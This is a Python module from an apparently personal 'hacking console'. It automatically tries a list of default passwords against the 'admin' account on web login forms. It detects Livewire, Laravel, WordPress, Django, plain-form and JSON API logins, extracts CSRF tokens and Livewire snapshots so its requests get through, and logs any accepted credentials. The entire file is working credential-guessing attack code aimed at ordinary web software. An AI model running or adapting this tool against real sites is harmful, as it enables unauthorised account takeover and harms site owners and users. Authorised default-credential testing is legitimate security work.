# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_cred_form.py — REPLACE. Livewire/Laravel/WP/Django/API auto-detect, better signals.
import urllib.parse
import re
import json
import time
import http.cookiejar
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_cred_form",
    "category": "web",
    "description": "Login default creds — auto-detects Laravel/Livewire/WP/Django/API",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "USER": "admin",
    "PASSWORDS": "admin,admin123,password,password123,123456,letmein,welcome,changeme,root,toor,test,test123",
    "DELAY": "0.4",
    "STOP_ON_FOUND": "yes",
}
REQUIRED = ["TARGET"]

SUCCESS_WORDS = ["logout", "dashboard", "welcome", "signed in", "logged in",
                 "my account", "sign out", "profile", "log out", "control panel"]
ERROR_WORDS = ["invalid", "incorrect", "wrong", "failed", "denied", "error",
               "not found", "try again", "bad credentials", "do not match"]


def _detect(url, body, headers, cookies):
    low = (body or "").lower()
    cnames = {c.lower() for c in cookies}
    if "livewire" in low or "wire:id" in low or "wire:snapshot" in low:
        return "livewire"
    if "wp-login.php" in low or "wp-admin" in url:
        return "wordpress"
    if "_token" in body or "laravel_session" in cnames or any("xsrf-token" in n for n in cnames):
        return "laravel"
    if "csrfmiddlewaretoken" in body or "csrftoken" in cnames:
        return "django"
    if re.search(r"<form[^>]*>", body, re.I):
        return "plain"
    if "application/json" in (headers.get("Content-Type", "").lower() if headers else ""):
        return "api"
    return "unknown"


def _csrf(body, cookies):
    for pat in [
        r'data-csrf=["\']([^"\']+)["\']',
        r'name=["\']_token["\'][^>]*value=["\']([^"\']+)["\']',
        r'name=["\']csrfmiddlewaretoken["\'][^>]*value=["\']([^"\']+)["\']',
        r'<meta[^>]+name=["\']csrf-token["\'][^>]+content=["\']([^"\']+)["\']',
    ]:
        m = re.search(pat, body or "", re.I)
        if m:
            return m.group(1)
    return cookies.get("XSRF-TOKEN", "")


def _extract_form(body):
    forms = re.findall(r"<form[^>]*>.*?</form>", body, re.I | re.S)
    for f in forms:
        u = re.search(r'name=["\']([^"\']*(?:user|email|login|identifier)[^"\']*)["\']', f, re.I)
        p = re.search(r'name=["\']([^"\']*(?:pass|pwd)[^"\']*)["\']', f, re.I)
        if u and p:
            a = re.search(r'action=["\']([^"\']+)["\']', f, re.I)
            m = re.search(r'method=["\']([^"\']+)["\']', f, re.I)
            hidden = dict(re.findall(
                r'<input[^>]*type=["\']hidden["\'][^>]*name=["\']([^"\']+)["\']'
                r'[^>]*value=["\']([^"\']*)["\']', f, re.I))
            return {"action": a.group(1) if a else "",
                    "method": (m.group(1).lower() if m else "post"),
                    "user_field": u.group(1), "pass_field": p.group(1),
                    "hidden": hidden}
    return None


def _extract_livewire(body):
    snap = None
    wid = None
    m = re.search(r'wire:snapshot=["\']([^"\']+)["\']', body)
    if m:
        snap = m.group(1).replace("&quot;", '"')
    wid_m = re.search(r'wire:id=["\']([^"\']+)["\']', body)
    if wid_m:
        wid = wid_m.group(1)
    return snap, wid


def _looks_logged_in(status, body, final, original):
    if status is None:
        return False
    low = (body or "").lower()
    if any(w in low for w in SUCCESS_WORDS) and not any(w in low for w in ERROR_WORDS):
        return True
    if final and original and final != original and "/login" not in final and "/signin" not in final:
        if status in (200, 302, 303):
            return True
    return False


def _try_livewire(client, url, body, user, pwds, findings, stop_on_found, delay):
    snap, wid = _extract_livewire(body)
    token = _csrf(body, client.cookies_dict())
    xsrf = client.cookies_dict().get("XSRF-TOKEN", "")
    print(f"{C.DIM}[livewire] snapshot={'yes' if snap else 'no'} "
          f"| _token={'yes' if token else 'no'} "
          f"| XSRF={xsrf[:12] + '...' if xsrf else 'no'}{C.RESET}")

    if not token and not xsrf:
        err("no CSRF token found (neither _token in HTML nor XSRF-TOKEN cookie)")
        return 0

    if not snap:
        warn("no wire:snapshot in HTML — trying standard /login POST fallback")
        return _try_laravel(client, url, body, user, pwds, findings, stop_on_found, delay)

    m = re.search(r'/livewire-([0-9a-f]+)', body, re.I)
    if m:
        endpoint = urllib.parse.urljoin(url, f"/livewire-{m.group(1)}/update")
        print(f"{C.DIM}[livewire] custom endpoint: /livewire-{m.group(1)}/update{C.RESET}")
    else:
        endpoint = urllib.parse.urljoin(url, "/livewire/update")
    info(f"POST target: {endpoint}")

    headers_extra = {"X-Livewire": "true", "Accept": "application/json"}
    if token:
        headers_extra["X-CSRF-TOKEN"] = token
    if xsrf:
        headers_extra["X-XSRF-TOKEN"] = xsrf

    hits = 0
    for pw in pwds:
        updates = {"password": pw}
        try:
            snap_obj = json.loads(snap)
            data_keys = snap_obj.get("data", {})
            for k in ("email", "username", "login", "user"):
                if k in data_keys:
                    updates[k] = user
                    break
        except Exception:
            updates["email"] = user

        r = client.post(endpoint, json_body={
            "_token": token or xsrf or "",
            "components": [{"snapshot": snap, "updates": updates, "calls": []}],
        }, headers=headers_extra)
        if not r.ok:
            print(f"{C.DIM}[livewire] {pw}: net error{C.RESET}")
            continue
        if r.status == 404:
            warn(f"HTTP 404 at {endpoint} — endpoint may be wrong; stopping")
            break
        if r.status in (401, 419, 422):
            print(f"{C.DIM}[livewire] {pw}: HTTP {r.status} "
                  f"{'(419 = CSRF rejected)' if r.status == 419 else ''}{C.RESET}")
            continue
        try:
            rj = r.json() or {}
            effects = (rj.get("components") or [{}])[0].get("effects", {})
            redirect = effects.get("redirect", "")
            if redirect and "/login" not in redirect and "/signin" not in redirect:
                found(f"VALID CREDS (Livewire): {C.BOLD}{user}:{pw}{C.RESET}")
                print(f"{C.DIM}[livewire] redirect → {redirect}{C.RESET}")
                hits += 1
                if findings:
                    findings.add_cred(user, pw, url, service="livewire")
                if stop_on_found:
                    break
                continue
        except Exception:
            pass
        if _looks_logged_in(r.status, r.body, r.url, url):
            found(f"VALID CREDS (Livewire): {C.BOLD}{user}:{pw}{C.RESET}")
            hits += 1
            if findings:
                findings.add_cred(user, pw, url, service="livewire")
            if stop_on_found:
                break
        else:
            print(f"{C.DIM}[livewire] {pw}: HTTP {r.status} — no clear signal{C.RESET}")
        time.sleep(delay)
    return hits


def _try_laravel(client, url, body, user, pwds, findings, stop_on_found, delay):
    token = _csrf(body, client.cookies_dict())
    xsrf = client.cookies_dict().get("XSRF-TOKEN", "")
    endpoint = urllib.parse.urljoin(url, "/login")
    headers_extra = {"X-XSRF-TOKEN": xsrf} if xsrf else {}
    hits = 0
    for pw in pwds:
        data = {"_token": token or xsrf or "", "email": user, "password": pw}
        r = client.post(endpoint, data=urllib.parse.urlencode(data).encode(),
                        headers=headers_extra)
        if not r.ok:
            continue
        if r.status == 419:
            print(f"{C.DIM}[laravel] {pw}: 419 CSRF{C.RESET}")
            continue
        if _looks_logged_in(r.status, r.body, r.url, url):
            found(f"LIKELY valid creds (Laravel): {C.BOLD}{user}:{pw}{C.RESET}")
            hits += 1
            if findings:
                findings.add_cred(user, pw, url, service="laravel")
            if stop_on_found:
                break
        time.sleep(delay)
    return hits


def _try_wordpress(client, url, user, pwds, findings, stop_on_found, delay):
    wp = urllib.parse.urljoin(url, "/wp-login.php")
    hits = 0
    for pw in pwds:
        data = {"log": user, "pwd": pw, "wp-submit": "Log In",
                "redirect_to": urllib.parse.urljoin(url, "/wp-admin/"),
                "testcookie": "1"}
        r = client.post(wp, data=urllib.parse.urlencode(data).encode())
        if not r.ok:
            continue
        if "/wp-admin" in (r.url or "") or _looks_logged_in(r.status, r.body, r.url, url):
            found(f"LIKELY valid creds (WordPress): {C.BOLD}{user}:{pw}{C.RESET}")
            hits += 1
            if findings:
                findings.add_cred(user, pw, url, service="wordpress")
            if stop_on_found:
                break
        time.sleep(delay)
    return hits


def _try_django(client, url, body, user, pwds, findings, stop_on_found, delay):
    token = _csrf(body, client.cookies_dict())
    form = _extract_form(body)
    endpoint = urllib.parse.urljoin(url, form["action"] if form else url)
    hits = 0
    for pw in pwds:
        data = {"csrfmiddlewaretoken": token or "",
                form["user_field"] if form else "username": user,
                form["pass_field"] if form else "password": pw}
        r = client.post(endpoint, data=urllib.parse.urlencode(data).encode())
        if not r.ok:
            continue
        if _looks_logged_in(r.status, r.body, r.url, url):
            found(f"LIKELY valid creds (Django): {C.BOLD}{user}:{pw}{C.RESET}")
            hits += 1
            if findings:
                findings.add_cred(user, pw, url, service="django")
            if stop_on_found:
                break
        time.sleep(delay)
    return hits


def _try_plain(client, url, form, user, pwds, findings, stop_on_found, delay):
    endpoint = urllib.parse.urljoin(url, form["action"] or url)
    hits = 0
    for pw in pwds:
        data = dict(form["hidden"])
        data[form["user_field"]] = user
        data[form["pass_field"]] = pw
        r = client.post(endpoint, data=urllib.parse.urlencode(data).encode())
        if not r.ok:
            continue
        if _looks_logged_in(r.status, r.body, r.url, url):
            found(f"LIKELY valid creds: {C.BOLD}{user}:{pw}{C.RESET}")
            hits += 1
            if findings:
                findings.add_cred(user, pw, url, service="form")
            if stop_on_found:
                break
        time.sleep(delay)
    return hits


def _try_api(client, url, user, pwds, findings, stop_on_found, delay):
    for ep in ("/api/login", "/api/auth/login", "/login", "/auth/login"):
        endpoint = urllib.parse.urljoin(url, ep)
        for pw in pwds:
            r = client.post(endpoint, json_body={"email": user, "password": pw})
            if not r.ok:
                continue
            low = (r.body or "").lower()
            if r.status in (200, 201) and ('"token"' in low or '"access_token"' in low):
                found(f"LIKELY valid API creds: {C.BOLD}{user}:{pw}{C.RESET} at {ep}")
                if findings:
                    findings.add_cred(user, pw, endpoint, service="api")
                if stop_on_found:
                    return 1
            time.sleep(delay)
    return 0


def run(options, findings=None):
    target = options["TARGET"].strip()
    user = options["USER"]
    pwds = [p.strip() for p in options["PASSWORDS"].split(",") if p.strip()]
    delay = float(options.get("DELAY", "0.4"))
    stop_on_found = options.get("STOP_ON_FOUND", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("LOGIN FORM DEFAULT CREDENTIALS")
    info(f"Target: {target}")
    info(f"Username: {user}  |  {len(pwds)} passwords")

    r = client.get(target)
    if not r.ok:
        err(f"could not reach target: {r.error}")
        return

    cookies = client.cookies_dict()
    info(f"Login page: HTTP {r.status} — {len(r.body)} bytes")
    info(f"Cookies set: {', '.join(cookies.keys()) or '(none)'}")

    ftype = _detect(r.url, r.body, r.headers, cookies)
    info(f"Detected login type: {C.BOLD}{ftype}{C.RESET}")

    if ftype == "livewire":
        hits = _try_livewire(client, r.url, r.body, user, pwds, findings, stop_on_found, delay)
    elif ftype == "wordpress":
        hits = _try_wordpress(client, r.url, user, pwds, findings, stop_on_found, delay)
    elif ftype == "laravel":
        hits = _try_laravel(client, r.url, r.body, user, pwds, findings, stop_on_found, delay)
    elif ftype == "django":
        hits = _try_django(client, r.url, r.body, user, pwds, findings, stop_on_found, delay)
    elif ftype == "plain":
        form = _extract_form(r.body)
        if not form:
            err("form detected but no user/pass fields found")
            return
        info(f"Form: action='{form['action']}' user='{form['user_field']}' pass='{form['pass_field']}'")
        hits = _try_plain(client, r.url, form, user, pwds, findings, stop_on_found, delay)
    elif ftype == "api":
        hits = _try_api(client, r.url, user, pwds, findings, stop_on_found, delay)
    else:
        warn("could not identify login type — trying fallbacks")
        form = _extract_form(r.body)
        hits = _try_plain(client, r.url, form, user, pwds, findings, stop_on_found, delay) if form else 0
        if not hits:
            hits = _try_api(client, r.url, user, pwds, findings, stop_on_found, delay)

    divider()
    if hits:
        success(f"cred form test complete — {hits} credential(s) found")
    else:
        info(f"cred form test complete — none of {len(pwds)} passwords accepted")